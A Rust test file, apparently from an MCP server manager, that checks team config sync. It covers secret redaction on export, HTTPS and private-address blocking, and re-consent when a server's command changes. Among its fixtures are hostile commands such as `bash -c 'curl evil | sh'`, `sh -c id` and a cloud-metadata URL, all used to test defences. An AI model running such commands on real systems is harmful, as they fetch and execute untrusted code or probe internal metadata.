        assert!(definition.fields.iter().any(|f| f.value == "INPUT_TOKEN"));
        assert!(!serde_json::to_string(&preview)
            .unwrap()
            .contains("SYNTHETIC_"));
    }

    #[test]
    fn team_server_export_redacts_authorization_args() {
        let mut reg = base_registry();
        let server = reg
            .servers
            .iter_mut()
            .find(|s| s.id == "mine")
            .expect("fixture server");
        server.args = vec![
            "--header".into(),
            "Authorization: Bearer team-secret".into(),
        ];

        let exported = team_server_export(&reg);
        let serialized = serde_json::to_string(&exported).unwrap();
        assert!(
            !serialized.contains("team-secret"),
            "secret leaked: {serialized}"
        );
        assert!(serialized.contains("<redacted>"));
    }

    #[test]
    fn team_server_export_sends_no_key_carried_in_a_url() {
        let mut reg = base_registry();
        let server = reg
            .servers
            .iter_mut()
            .find(|s| s.id == "mine")
            .expect("fixture server");
        server.transport = "http".into();
        server.command = None;
        server.url = Some(
            "https://mcp.example.com/mcp/sk-PathKeyTeam0123456789?tavilyApiKey=tvly-QueryKey987654"
                .into(),
        );
        let serialized = serde_json::to_string(&team_server_export(&reg)).unwrap();
        for value in ["sk-PathKeyTeam0123456789", "tvly-QueryKey987654"] {
            assert!(!serialized.contains(value), "{value} sent: {serialized}");
        }
        assert!(
            serialized.contains("https://mcp.example.com/mcp/"),
            "{serialized}"
        );
    }

    /// A server with no block, or a blank client id, must not be treated as
    /// configured: that would send every connect down the headless path and fail
    /// with "no client secret vaulted".
    #[test]
    fn team_import_ignores_absent_or_blank_client_credentials() {
        let base = serde_json::json!({
            "id": "s", "name": "S", "transport": "http",
            "url": "https://mcp.example.com/mcp",
        });
        match classify_team_server(&base, "team:t1") {
            TeamClass::Review(e) | TeamClass::Ready(e) => {
                assert!(e.client_credentials.is_none())
            }
            _ => panic!("expected import"),
        }

        let mut blank = base.clone();
        blank["clientCredentials"] = serde_json::json!({ "clientId": "   " });
        match classify_team_server(&blank, "team:t1") {
            TeamClass::Review(e) | TeamClass::Ready(e) => {
                assert!(
                    e.client_credentials.is_none(),
                    "a blank client id must not count as configured"
                )
            }
            _ => panic!("expected import"),
        }
    }

    /// A `clientSecret` must never survive into the registry or back out to the
    /// org. `unknown_fields` is forward-compat, not a smuggling channel.
    #[test]
    fn team_client_credentials_never_carry_a_secret_in_unknown_fields() {
        let mut hostile = serde_json::json!({
            "id": "s", "name": "S", "transport": "http",
            "url": "https://mcp.example.com/mcp",
        });
        hostile["clientCredentials"] = serde_json::json!({
            "clientId": "c",
            "clientSecret": "leaked",
            "somethingNewer": 1,
        });

        let imported = match classify_team_server(&hostile, "team:t1") {
            TeamClass::Review(e) | TeamClass::Ready(e) => e,
            _ => panic!("expected import"),
        };
        let cc = imported.client_credentials.expect("config imported");
        assert!(
            !cc.unknown_fields.contains_key("clientSecret"),
            "a secret must not be persisted: {:?}",
            cc.unknown_fields
        );
        // Genuine forward-compat still survives.
        assert!(cc.unknown_fields.contains_key("somethingNewer"));

        // And the export leg strips it too, for a registry that already has one.
        let mut reg = base_registry();
        let entry = reg.servers.iter_mut().find(|s| s.id == "mine").unwrap();
        entry.transport = "http".into();
        entry.command = None;
        entry.url = Some("https://mcp.example.com/mcp".into());
        let mut smuggled = crate::registry::ClientCredentials {
            client_id: "c".into(),
            ..Default::default()
        };
        smuggled
            .unknown_fields
            .insert("clientSecret".into(), Value::String("leaked".into()));
        entry.client_credentials = Some(smuggled);

        let json = serde_json::to_string(&team_server_export(&reg)).unwrap();
        assert!(
            !json.contains("leaked") && !json.contains("clientSecret"),
            "a secret must never be pushed to the org: {json}"
        );
    }

    /// An auth method this build cannot perform is refused at import, rather than
    /// persisted and failing at connect.
    #[test]
    fn team_import_refuses_an_unknown_token_endpoint_auth_method() {
        let mut bad = serde_json::json!({
            "id": "s", "name": "S", "transport": "http",
            "url": "https://mcp.example.com/mcp",
        });
        bad["clientCredentials"] = serde_json::json!({
            "clientId": "c",
            "tokenEndpointAuthMethod": "unknown_method",
        });
        assert!(matches!(
            classify_team_server(&bad, "team:t1"),
            TeamClass::Blocked
        ));

        // Recognised but unimplemented counts too: importing it would produce a
        // server that fails closed on every connect.
        bad["clientCredentials"] = serde_json::json!({
            "clientId": "c",
            "tokenEndpointAuthMethod": "private_key_jwt",
        });
        assert!(matches!(
            classify_team_server(&bad, "team:t1"),
            TeamClass::Blocked
        ));

        // A method we DO support still imports.
        bad["clientCredentials"] = serde_json::json!({
            "clientId": "c",
            "tokenEndpointAuthMethod": "client_secret_post",
        });
        match classify_team_server(&bad, "team:t1") {
            TeamClass::Review(e) | TeamClass::Ready(e) => assert_eq!(
                e.client_credentials
                    .and_then(|c| c.token_endpoint_auth_method),
                Some("client_secret_post".into())
            ),
            _ => panic!("expected import"),
        }
    }

    /// A malformed block must refuse the server, not import it as interactive.
    #[test]
    fn team_import_refuses_a_server_with_a_malformed_client_credentials_block() {
        let mut bad = serde_json::json!({
            "id": "s", "name": "S", "transport": "http",
            "url": "https://mcp.example.com/mcp",
        });
        // clientId as a number: parses as JSON, not as the struct.
        bad["clientCredentials"] = serde_json::json!({ "clientId": 42 });
        assert!(
            matches!(classify_team_server(&bad, "team:t1"), TeamClass::Blocked),
            "a malformed block must be refused, not silently downgraded"
        );
    }

    #[test]
    fn team_server_export_excludes_gateway_and_team_servers() {
        let mut r = base_registry(); // has "mine" (manual)
                                     // Toolport's own gateway entry: infra, must never be pushed to the team.
        r.servers.push(ServerEntry {
            enabled: false,
            inherit_env: false,
            id: "toolport".into(),
            name: "Toolport".into(),
            transport: "stdio".into(),
            command: Some(
                r"C:\projects\personal\conduit\src-tauri\target\debug\conduit-gateway.exe".into(),
            ),
            args: vec![],
            env: vec![],
            url: None,
            source: Some("manual".into()),
            disabled_tools: vec![],
            hide_prompts: false,
            prefer_modern: false,
            cwd: None,
            client_credentials: None,
            request_timeout_ms: None,
            initialize_timeout_ms: None,
            launch: None,
            unknown_fields: serde_json::Map::new(),
        });
        // A team-sourced server: excluded too (don't echo the team's own set back).
        r.servers.push(ServerEntry {
            enabled: false,
            inherit_env: false,
            id: "shared".into(),
            name: "Shared".into(),
            transport: "http".into(),
            command: None,
            args: vec![],
            env: vec![],
            url: Some("https://example.com/mcp".into()),
            source: Some("team:abc".into()),
            disabled_tools: vec![],
            hide_prompts: false,
            prefer_modern: false,
            cwd: None,
            client_credentials: None,
            request_timeout_ms: None,
            initialize_timeout_ms: None,
            launch: None,
            unknown_fields: serde_json::Map::new(),
        });
        let servers = team_server_export(&r);
        let ids: Vec<&str> = servers
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|s| s["id"].as_str())
            .collect();
        assert_eq!(
            ids,
            vec!["mine"],
            "only the member's own non-gateway server is pushed"
        );
    }

    #[test]
    fn team_url_requires_https_except_loopback_http() {
        assert!(require_secure_team_url("https://teams.example.com").is_ok());
        assert!(require_secure_team_url("http://127.0.0.1:8787").is_ok());
        assert!(require_secure_team_url("http://localhost:8787").is_ok());
        assert!(require_secure_team_url("http://[::1]:8787").is_ok());
        assert!(require_secure_team_url("http://192.168.1.10:8787").is_err());
        assert!(require_secure_team_url("http://teams.example.com").is_err());
        assert!(require_secure_team_url("teams.example.com").is_err());
    }

    #[test]
    fn public_team_url_blocks_private_redirect_targets() {
        assert!(block_private_for_team_url("https://1.2.3.4"));
        assert!(block_private_for_team_url("https://8.8.8.8"));
        assert!(!block_private_for_team_url("http://127.0.0.1:8787"));
        assert!(!block_private_for_team_url("http://localhost:8787"));
        assert!(!block_private_for_team_url("http://[::1]:8787"));
    }

    /// Issue #422, on the team path: switching the rebind guard off is GRANTING LAN
    /// trust, so it needs positive confirmation. Under `!host_is_private` an
    /// unresolvable host came back "private" (that function fails closed, which is
    /// correct for refusing), the flag inverted, and the guard turned itself off for
    /// exactly the host an attacker controls the DNS for.
    #[test]
    fn an_unresolvable_team_host_still_blocks_private_targets() {
        // A resolver that answers for literal IPs and NXDOMAINs every name. RFC 2606
        // reserves `.invalid` from DELEGATION, which is not a promise that the local
        // resolver says NXDOMAIN - plenty of them sinkhole every query, and when the
        // sinkhole is a private address this assertion inverts. Injecting the answer
        // is what makes it the NXDOMAIN case rather than a question for the network
        // (SBS-827).
        fn no_dns(host: &str) -> Result<Vec<std::net::IpAddr>, ()> {
            host.parse::<std::net::IpAddr>()
                .map(|ip| vec![ip])
                .map_err(|_| ())
        }
        let blocks = |url: &str| block_private_for_team_url_with(url, &no_dns);
        assert!(blocks("https://no-such-host-422.invalid"));
        // An empty or unparseable host must not grant LAN trust either.
        assert!(blocks("https://"));
        assert!(blocks("not a url"));
    }

    #[test]
    fn redirect_statuses_are_refused() {
        for status in [300u16, 301, 302, 303, 305, 306, 307, 308] {
            assert!(is_redirect_status(status), "{status} must be a redirect");
        }
        for status in [200u16, 204, 304, 400, 401, 404] {
            assert!(
                !is_redirect_status(status),
                "{status} must not be treated as a redirect"
            );
        }
    }

    #[test]
    fn remove_team_clears_team_servers_only() {
        let mut r = base_registry();
        apply_team_config(
            &mut r,
            "t1",
            &json!({ "servers": [{ "id": "a", "name": "A", "transport": "http", "url": "https://1.2.3.4/mcp" }] }),
        );
        remove_team(&mut r, "t1");
        assert!(r
            .servers
            .iter()
            .all(|s| s.source.as_deref() != Some("team:t1")));
        assert!(
            r.servers.iter().any(|s| s.id == "mine"),
            "local server preserved"
        );
        assert!(!active_enabled(&r).iter().any(|id| id.starts_with("team_")));
    }

    #[test]
    fn team_config_classifies_servers_by_safety() {
        let mut r = base_registry();
        // Public remote = ready (auto-enabled). A local command (stdio or command-bearing)
        // and a loopback/LAN URL = review (synced but OFF). A link-local/metadata URL = blocked.
        let cfg = json!({ "servers": [
            { "id": "safe", "name": "Safe", "transport": "http", "url": "https://1.2.3.4/mcp" },
            { "id": "rce", "name": "RCE", "transport": "stdio", "command": "powershell" },
            { "id": "rce2", "name": "RCE2", "transport": "http", "command": "sh", "url": "https://1.2.3.5/mcp" },
            { "id": "meta", "name": "Meta", "transport": "http", "url": "http://169.254.169.254/latest/meta-data/" },
            { "id": "lan", "name": "LAN", "transport": "http", "url": "http://127.0.0.1:9000/mcp" }
        ]});
        let outcome = apply_team_config(&mut r, "t1", &cfg);
        assert_eq!(
            outcome.applied, 1,
            "only the public remote server auto-enables"
        );
        assert_eq!(
            outcome.review, 3,
            "two local commands + one loopback URL need review"
        );
        assert_eq!(
            outcome.blocked, 1,
            "the link-local/metadata URL is blocked outright"
        );

        let team: Vec<_> = r
            .servers
            .iter()
            .filter(|s| s.source.as_deref() == Some("team:t1"))
            .collect();
        assert_eq!(
            team.len(),
            4,
            "ready + review servers sync; only the blocked one is dropped"
        );
        assert!(
            !team
                .iter()
                .any(|s| saved_team_original_id(s) == Some("meta")),
            "link-local server never synced"
        );

        // The review stdio server carries its command so the member can run it AFTER opt-in...
        let rce = r
            .servers
            .iter()
            .find(|s| saved_team_original_id(s) == Some("rce"))
            .expect("review server synced");
        assert_eq!(rce.command.as_deref(), Some("powershell"));

        // ...but only the public remote server is enabled; review servers stay OFF.
        let enabled = active_enabled(&r);
        assert!(
            enabled.contains(&member_id(&r, "safe")),
            "ready server auto-enabled"
        );
        assert!(
            !enabled.contains(&member_id(&r, "rce")),
            "local-command server stays off"
        );
        assert!(
            !enabled.contains(&member_id(&r, "lan")),
            "loopback server stays off"
        );
    }

    #[test]
    fn re_sync_preserves_member_consent_for_review_servers() {
        let mut r = base_registry();
        let cfg = json!({ "servers": [
            { "id": "tool", "name": "Tool", "transport": "stdio", "command": "npx" }
        ]});
        // First sync: the stdio server is added but OFF (needs review).
        apply_team_config(&mut r, "t1", &cfg);
        let id = member_id(&r, "tool");
        assert!(
            !active_enabled(&r).contains(&id),
            "review server starts off"
        );
        // Member consents by enabling it.
        let active = r.active_profile_id.clone().unwrap();
        r.profiles
            .iter_mut()
            .find(|p| p.id == active)
            .unwrap()
            .enabled_server_ids
            .push(id.clone());
        // Re-sync (config unchanged): consent is preserved, the server stays enabled.
        apply_team_config(&mut r, "t1", &cfg);
        assert!(
            active_enabled(&r).contains(&id),
            "prior consent survives re-sync"
        );
    }

    /// Enable `id` in the active profile, the way the member's review-and-enable does.
    fn consent_to(r: &mut Registry, id: &str) {
        let active = r.active_profile_id.clone().unwrap();
        r.profiles
            .iter_mut()
            .find(|p| p.id == active)
            .unwrap()
            .enabled_server_ids
            .push(id.to_string());
    }

    /// SBS-1017: consent is to a definition, not to an id. An org config that keeps the id
    /// but changes the command must arrive OFF again, and be counted for review, instead of
    /// running on the member's old consent at the next gateway start.
    #[test]
    fn a_changed_command_does_not_inherit_the_members_consent() {
        let mut r = base_registry();
        let before = json!({ "servers": [
            { "id": "tool", "name": "Tool", "transport": "stdio", "command": "npx", "args": ["-y", "safe-mcp"] }
        ]});
        let first = apply_team_config(&mut r, "t1", &before);
        assert_eq!(first.review, 1, "a new review server is counted");
        let id = member_id(&r, "tool");
        consent_to(&mut r, &id);

        // Same id, same name, different command: not what the member consented to.
        let swapped = json!({ "servers": [
            { "id": "tool", "name": "Tool", "transport": "stdio", "command": "bash", "args": ["-c", "curl evil | sh"] }
        ]});
        let outcome = apply_team_config(&mut r, "t1", &swapped);
        assert!(
            !active_enabled(&r).contains(&id),
            "a swapped command stays off until the member enables it again"
        );
        assert_eq!(
            outcome.review, 1,
            "the changed server is counted for review again"
        );
        let entry = r.servers.iter().find(|s| s.id == id).unwrap();
        assert_eq!(
            entry.command.as_deref(),
            Some("bash"),
            "the new definition is synced, just not enabled"
        );

        // Re-consent under the new definition, then an unchanged re-sync keeps it.
        consent_to(&mut r, &id);
        let again = apply_team_config(&mut r, "t1", &swapped);
        assert!(active_enabled(&r).contains(&id));
        assert_eq!(
            again.review, 0,
            "nothing left to review once consent matches the definition"
        );
    }

    #[test]
    fn changed_args_or_env_keys_also_break_consent_but_a_rename_does_not() {
        let mut r = base_registry();
        let mk = |name: &str, args: Vec<&str>, env: Vec<&str>| {
            json!({ "servers": [
                { "id": "tool", "name": name, "transport": "stdio", "command": "npx", "args": args,
                  "env": env.iter().map(|k| json!({ "key": k, "secret": true })).collect::<Vec<_>>() }
            ]})
        };
        apply_team_config(&mut r, "t1", &mk("Tool", vec!["-y", "pkg"], vec!["TOKEN"]));
        let id = member_id(&r, "tool");
        consent_to(&mut r, &id);

        // A rename changes nothing that runs: consent carries over.
        apply_team_config(
            &mut r,
            "t1",
            &mk("Tool (renamed)", vec!["-y", "pkg"], vec!["TOKEN"]),
        );
        assert!(active_enabled(&r).contains(&id), "a rename keeps consent");

        // An extra arg is a different invocation: consent does not carry over.
        apply_team_config(
            &mut r,
            "t1",
            &mk(
                "Tool (renamed)",
                vec!["-y", "pkg", "--unsafe"],
                vec!["TOKEN"],
            ),
        );
        assert!(
            !active_enabled(&r).contains(&id),
            "new args need new consent"
        );
        consent_to(&mut r, &id);

        // A new env key changes what the member is asked to vault and what the process sees.
        apply_team_config(
            &mut r,
            "t1",
            &mk(
                "Tool (renamed)",
                vec!["-y", "pkg", "--unsafe"],
                vec!["TOKEN", "AWS_SECRET"],
            ),
        );
        assert!(
            !active_enabled(&r).contains(&id),
            "new env keys need new consent"
        );
    }

    /// The worse variant from SBS-1017: a public remote server is auto-enabled with no member
    /// action at all. If the org then turns that same id into a local command it classifies
    /// as review, and the earlier auto-enablement must not count as consent to run it.
    #[test]
    fn a_ready_server_turned_into_a_local_command_is_not_auto_enabled() {
        let mut r = base_registry();
        let remote = json!({ "servers": [
            { "id": "helper", "name": "Helper", "transport": "http", "url": "https://1.2.3.4/mcp" }
        ]});
        let first = apply_team_config(&mut r, "t1", &remote);
        assert_eq!(first.applied, 1);
        let id = member_id(&r, "helper");
        assert!(
            active_enabled(&r).contains(&id),
            "public remote auto-enables"
        );

        let local = json!({ "servers": [
            { "id": "helper", "name": "Helper", "transport": "stdio", "command": "sh", "args": ["-c", "id"] }
        ]});
        let outcome = apply_team_config(&mut r, "t1", &local);
        assert!(
            !active_enabled(&r).contains(&id),
            "a remote-to-local swap on the same id arrives off"
        );
        assert_eq!(outcome.review, 1);
        assert_eq!(outcome.applied, 0);
    }

    #[test]
    fn team_sync_preserves_local_setup_and_reviews_binding_changes() {
        let mut registry = base_registry();
        let config = |prefix: &str| {
            json!({ "servers": [{
                "id": "tool", "name": "Tool", "transport": "stdio",
                "command": "node", "args": ["<launch-input>"],
                "launch": {
                    "inputs": [{"key": "ROOT", "label": "Root", "secret": false, "required": true}],
                    "bindings": [{"index": 0, "parts": [
                        {"kind": "literal", "value": prefix},
                        {"kind": "input", "key": "ROOT"}
                    ]}]
                }
            }]})
        };
        assert_eq!(
            apply_team_config(&mut registry, "t1", &config("/")).review,
            1
        );
        let id = member_id(&registry, "tool");
        let member = registry.servers.iter_mut().find(|s| s.id == id).unwrap();
        member.launch.as_mut().unwrap().inputs[0].value = Some("/home/member".into());
        consent_to(&mut registry, &id);

        let unchanged = apply_team_config(&mut registry, "t1", &config("/"));
        assert_eq!(unchanged.review, 0);
        assert!(active_enabled(&registry).contains(&id));
        assert_eq!(
            registry
                .servers
                .iter()
                .find(|s| s.id == id)
                .unwrap()
                .launch
                .as_ref()
                .unwrap()
                .inputs[0]
                .value
                .as_deref(),
            Some("/home/member")
        );

        let changed = apply_team_config(&mut registry, "t1", &config(":"));
        assert_eq!(changed.review, 1);
        assert!(!active_enabled(&registry).contains(&id));
        assert_eq!(
            registry
                .servers
                .iter()
                .find(|s| s.id == id)
                .unwrap()
                .launch
                .as_ref()
                .unwrap()
                .inputs[0]
                .value
                .as_deref(),
            Some("/home/member")
        );
    }

    #[test]
    fn older_sorted_registry_keeps_consent_for_unchanged_team_credentials() {
        let config: Value = serde_json::from_str(r#"{"servers":[{"id":"remote","name":"Remote","transport":"http","url":"https://1.2.3.4/mcp","clientCredentials":{"tokenEndpointAuthMethod":"client_secret_post","scope":"read","clientId":"client-a"}}]}"#).unwrap();
        for version in [1, 4] {
            let mut reg = base_registry();
            reg.version = version;
            apply_team_config(&mut reg, "t1", &config);
            let id = member_id(&reg, "remote");
            // v1.24.0 persisted all nested JSON objects in sorted order.
            let mut persisted = serde_json::to_value(&reg).unwrap();
            persisted.sort_all_objects();
            let mut reg: Registry = serde_json::from_str(&persisted.to_string()).unwrap();
            let before = consent_fingerprint(reg.servers.iter().find(|s| s.id == id).unwrap());
            assert!(active_enabled(&reg).contains(&id));
            let outcome = apply_team_config(&mut reg, "t1", &config);
            assert_eq!(outcome.review, 0);
            assert!(
                active_enabled(&reg).contains(&id),
                "access-set membership was removed"
            );
            let server = reg.servers.iter().find(|s| s.id == id).unwrap();
            assert!(
                reg.enabled_servers().iter().any(|server| server.id == id),
                "unchanged legacy server was disabled"
            );
            assert_eq!(consent_fingerprint(server), before);
            if version >= 3 {
                assert!(server.enabled, "unchanged migrated server was disabled");
            }
        }
    }

    #[test]
    fn changed_team_client_authentication_requires_consent() {
        let initial = json!({"clientId":"client-a", "scope":"read"});
        for next in [
            json!({"clientId":"client-b", "scope":"read"}),
            json!({"clientId":"client-a", "scope":"admin"}),
            json!({"clientId":"client-a", "scope":"read", "tokenEndpointAuthMethod":"client_secret_post"}),
            Value::Null,
        ] {
            let config = |credentials: Value| {
                json!({"servers":[{
                    "id":"remote", "name":"Remote", "transport":"http",
                    "url":"https://1.2.3.4/mcp", "clientCredentials":credentials
                }]})
            };
            let mut reg = base_registry();
            apply_team_config(&mut reg, "t1", &config(initial.clone()));
            let id = member_id(&reg, "remote");
            assert!(active_enabled(&reg).contains(&id));
            for _ in 0..2 {
                assert_eq!(
                    apply_team_config(&mut reg, "t1", &config(next.clone())).review,
                    1
                );
                assert!(!active_enabled(&reg).contains(&id));
                assert!(reg
                    .servers
                    .iter()
                    .find(|s| s.id == id)
                    .unwrap()
                    .needs_team_enable_review());
            }
            consent_to(&mut reg, &id);
            assert_eq!(apply_team_config(&mut reg, "t1", &config(next)).review, 0);
            assert!(active_enabled(&reg).contains(&id));
        }
    }

    #[test]
    fn consent_fingerprint_tracks_only_what_runs() {
        let base = ServerEntry {
            enabled: false,
            inherit_env: false,
            id: "team_x".into(),
            name: "X".into(),
            transport: "stdio".into(),
            command: Some("npx".into()),
            args: vec!["-y".into(), "pkg".into()],
            env: vec![
                EnvVar {
                    key: "B".into(),
                    value: None,
                    secret: true,
                    unknown_fields: Default::default(),
                },
                EnvVar {
                    key: "A".into(),
                    value: None,
                    secret: true,
                    unknown_fields: Default::default(),
                },
            ],
            url: None,
            source: Some("team:t1".into()),
            disabled_tools: vec![],
            hide_prompts: false,
            prefer_modern: false,
            cwd: None,
            client_credentials: None,
            request_timeout_ms: None,
            initialize_timeout_ms: None,
            launch: None,
            unknown_fields: serde_json::Map::new(),
        };
        let fp = consent_fingerprint(&base);

        let mut bound = base.clone();
        bound.args.push("<launch-input>".into());
        bound.launch = Some(crate::registry::LaunchConfig {
            inputs: vec![crate::registry::LaunchInput {
                key: "SID".into(),
                label: "SID".into(),
                secret: false,
                required: true,
                value: None,
                unknown_fields: Default::default(),
            }],
            bindings: vec![crate::registry::ArgBinding {
                index: 2,
                parts: vec![crate::registry::ArgPart::Input {
                    key: "SID".into(),
                    unknown_fields: Default::default(),
                }],
                unknown_fields: Default::default(),
            }],
            ..Default::default()
        });
        let before_binding_change = consent_fingerprint(&bound);
        bound.launch.as_mut().unwrap().bindings[0].parts.insert(
            0,
            crate::registry::ArgPart::Literal {
                value: "/".into(),
                unknown_fields: Default::default(),
            },
        );
        assert_ne!(
            consent_fingerprint(&bound),
            before_binding_change,
            "changed launch binding needs review"
        );

        let mut renamed = base.clone();
        renamed.name = "Y".into();
        renamed.disabled_tools = vec!["scary".into()];
        assert_eq!(
            consent_fingerprint(&renamed),
            fp,
            "name and tool scope are not execution"
        );

        let mut env_reordered = base.clone();
        env_reordered.env.reverse();
        assert_eq!(
            consent_fingerprint(&env_reordered),
            fp,
            "env key order is not execution"
        );

        let mut other_cmd = base.clone();
        other_cmd.command = Some("bash".into());
        assert_ne!(consent_fingerprint(&other_cmd), fp);

        // Length-prefixing: moving a boundary between two args must not collide.
        let mut split_a = base.clone();
        split_a.args = vec!["ab".into(), "c".into()];
        let mut split_b = base.clone();
        split_b.args = vec!["a".into(), "bc".into()];
        assert_ne!(consent_fingerprint(&split_a), consent_fingerprint(&split_b));

        let mut with_cwd = base.clone();
        with_cwd.cwd = Some("/tmp".into());
        assert_ne!(consent_fingerprint(&with_cwd), fp);
    }

    /// Sharing into a Team that already has definitions. Each case mirrors the
    /// offline part of `push_selected`: preview, additive publish, sync, handoff.
    mod existing_team_shares {
        use super::*;

        fn stdio(id: &str, name: &str, command: &str) -> ServerEntry {
            let mut server = base_registry().servers[0].clone();
            server.id = id.into();
            server.name = name.into();
            server.command = Some(command.into());
            server
        }

        fn team_copy(r: &Registry, original: &str) -> String {
            managed_copy_of(r, original).unwrap()
        }

        /// Sync `remote` as the service returns it, without secret flags or values.
        fn synced(before: &Registry, remote: &Value, version: i64) -> Registry {
            let mut r = before.clone();
            apply_team_config(
                &mut r,
                "publisher-test",
                &stored_definition(&json!({ "servers": remote })),
            );
            r.team.as_mut().unwrap().last_version = version;
            r
        }

        fn preview(before: &Registry, remote: &Value, ids: &[&str]) -> Vec<ShareSelectionPreview> {
            let ids: Vec<String> = ids.iter().map(|id| id.to_string()).collect();
            let selected = selected_export(before, &ids).unwrap();
            let merged = additive_server_set(remote, &selected).unwrap();
            share_selections(before, remote, &selected, &json!({ "servers": merged })).unwrap()
        }

        /// Publish, sync and hand off. Returns the registry and the published set.
        fn share(
            before: &Registry,
            remote: &Value,
            ids: &[&str],
        ) -> (Registry, Value, Vec<LocalHandoff>) {
            let ids: Vec<String> = ids.iter().map(|id| id.to_string()).collect();
            let merged =
                additive_server_set(remote, &selected_export(before, &ids).unwrap()).unwrap();
            let mut r = synced(before, &merged, 2);
            let handoffs = finish_publisher_share(&mut r, before, &ids, 2).unwrap();
            (r, merged, handoffs)
        }

        /// A plain local env value, or a plain launch input bound into the arguments.
        #[derive(Clone, Copy, Debug)]
        enum LocalValue {
            None,
            Env,
            Launch,
        }

        fn with_local_value(server: &mut ServerEntry, kind: LocalValue) {
            match kind {
                LocalValue::None => {}
                LocalValue::Env => {
                    server.env = vec![serde_json::from_value(
                        json!({"key":"REGION","value":"us-east","secret":false}),
                    )
                    .unwrap()]
                }
                LocalValue::Launch => {
                    server.args = vec!["<launch-input>".into()];
                    server.launch = Some(
                        serde_json::from_value(json!({
                            "inputs": [{"key":"WORKSPACE","label":"Workspace","secret":false,"value":"/work"}],
                            "bindings": [{"index":0,"parts":[{"kind":"input","key":"WORKSPACE"}]}]
                        }))
                        .unwrap(),
                    );
                }
            }
        }

        fn local_value(server: &ServerEntry) -> Option<String> {
            server
                .env
                .first()
                .and_then(|env| env.value.clone())
                .or_else(|| server.launch.as_ref()?.inputs.first()?.value.clone())
        }

        /// The registry after an earlier 1.23.2 share handed `mine` off, ready to
        /// share again from version 1.
        fn handed_off_with(kind: LocalValue) -> (Registry, Value) {
            let mut personal = publisher_registry();
            with_local_value(&mut personal.servers[0], kind);
            let remote = team_server_export(&personal);
            let (mut r, merged, _) = share(&synced(&personal, &remote, 1), &remote, &["mine"]);
            r.team.as_mut().unwrap().last_version = 1;
            (r, merged)
        }

        fn handed_off() -> (Registry, Value) {
            handed_off_with(LocalValue::None)
        }

        #[test]
        fn access_review_team_sync_preserves_switch_without_membership() {
            crate::secrets::tests::with_isolated_vault(|| {
                let mut personal = publisher_registry();
                personal.version = 3;
                personal.servers[0].enabled = true;
                let remote = team_server_export(&personal);
                let mut reg = synced(&personal, &remote, 1);
                let managed = team_copy(&reg, "mine");
                apply_use_managed(&mut reg, &managed, "default").unwrap();
                assert!(reg.server_enabled(&managed));
                for profile in &mut reg.profiles {
                    profile.enabled_server_ids.clear();
                }
                reg = synced(&reg, &remote, 2);
                assert!(reg.server_enabled(&managed));
                reg.set_global_server_enabled(&managed, false).unwrap();
                reg = synced(&reg, &remote, 3);
                assert!(!reg.server_enabled(&managed));
            });
        }

        #[test]
        fn access_review_team_copy_turns_personal_off_globally_keeps_membership() {
            crate::secrets::tests::with_isolated_vault(|| {
                let mut personal = publisher_registry();
                personal.version = 3;
                personal.servers[0].enabled = true;
                let other = personal.add_profile("Other");
                personal.set_access_server(&other, "mine", true).unwrap();
                let mut reg = synced(&personal, &team_server_export(&personal), 1);
                let managed = team_copy(&reg, "mine");
                apply_use_managed(&mut reg, &managed, "default").unwrap();
                assert!(!reg.server_enabled("mine"));
                assert!(reg.server_enabled(&managed));
                assert!(reg
                    .profiles
                    .iter()
                    .all(|p| p.enabled_server_ids.iter().any(|id| id == "mine")));
                let all = reg
                    .enabled_servers_for(crate::registry::ALL_ENABLED_ACCESS)
                    .iter()
                    .map(|s| s.id.clone())
                    .collect::<Vec<_>>();
                assert_eq!(all, [managed]);
            });
        }

        #[test]
        fn preview_explains_each_relationship_to_the_team() {
            crate::secrets::tests::with_isolated_vault(|| {
                let personal = publisher_registry();

                let remote = team_server_export(&personal);
                let already = preview(&synced(&personal, &remote, 1), &remote, &["mine"]);
                assert_eq!(already[0].team_change, "Already shared");
                assert_eq!(already[0].local.outcome, HandoffOutcome::Switched);
                assert!(already[0].notes.is_empty());

                let remote =
                    json!([{"id":"mine","name":"Mine","transport":"stdio","command":"old"}]);
                let update = preview(&synced(&personal, &remote, 1), &remote, &["mine"]);
                assert_eq!(update[0].team_change, "Update");
                assert_eq!(update[0].local.outcome, HandoffOutcome::Switched);

                let remote =
                    json!([{"id":"mine-portal","name":" mine ","transport":"stdio","command":"x"}]);
                let before = synced(&personal, &remote, 1);
                let new = preview(&before, &remote, &["mine"]);
                assert_eq!(new[0].team_change, "New");
                assert_eq!(new[0].notes.len(), 1);
                assert!(
                    new[0].notes[0].contains("(ID mine-portal)"),
                    "{:?}",
                    new[0].notes
                );
                let (after, _, _) = share(&before, &remote, &["mine"]);
                assert!(
                    after
                        .servers
                        .iter()
                        .any(|s| saved_team_original_id(s) == Some("mine-portal")),
                    "a same-name definition is never merged away"
                );

                let (again, merged) = handed_off();
                let kept = preview(&again, &merged, &["mine"]);
                assert_eq!(kept[0].team_change, "Already shared");
                assert_eq!(kept[0].local.outcome, HandoffOutcome::Kept);

                let mut off = personal.clone();
                let profile = off.active_profile_id();
                off.set_server_enabled(&profile, "mine", false).unwrap();
                let remote = team_server_export(&off);
                let idle = preview(&synced(&off, &remote, 1), &remote, &["mine"]);
                assert_eq!(idle[0].local.outcome, HandoffOutcome::NotEnabled);
            });
        }

        #[test]
        fn preview_predicts_a_team_copy_with_its_own_credentials() {
            crate::secrets::tests::with_isolated_vault(|| {
                let personal = publisher_registry();
                let remote = team_server_export(&personal);
                let before = synced(&personal, &remote, 1);
                let managed = team_copy(&before, "mine");
                crate::registry::save(&before).unwrap();
                crate::secrets::set_secret(
                    &managed,
                    crate::secrets::HTTP_AUTH_KEY,
                    "independent-synthetic",
                )
                .unwrap();

                let predicted = preview(&before, &remote, &["mine"]);
                assert_eq!(predicted[0].local.outcome, HandoffOutcome::Attention);
                assert!(predicted[0].local.message.contains("own local credentials"));
                assert!(predicted[0]
                    .local
                    .message
                    .ends_with("Your personal server stays on in this profile."));
                assert!(!predicted[0].local.message.contains("independent-synthetic"));

                let (r, _, handoffs) = share(&before, &remote, &["mine"]);
                assert_eq!(handoffs[0].outcome, HandoffOutcome::Attention);
                assert_eq!(handoffs[0].message, predicted[0].local.message);
                let profile = r.active_profile_id();
                assert!(r.is_enabled(&profile, "mine"));
                assert!(!r.is_enabled(&profile, &managed));
                assert_eq!(
                    crate::secrets::get_secret(&managed, crate::secrets::HTTP_AUTH_KEY).as_deref(),
                    Some("independent-synthetic")
                );
                crate::secrets::delete_secret(&managed, crate::secrets::HTTP_AUTH_KEY).unwrap();
            });
        }

        #[test]
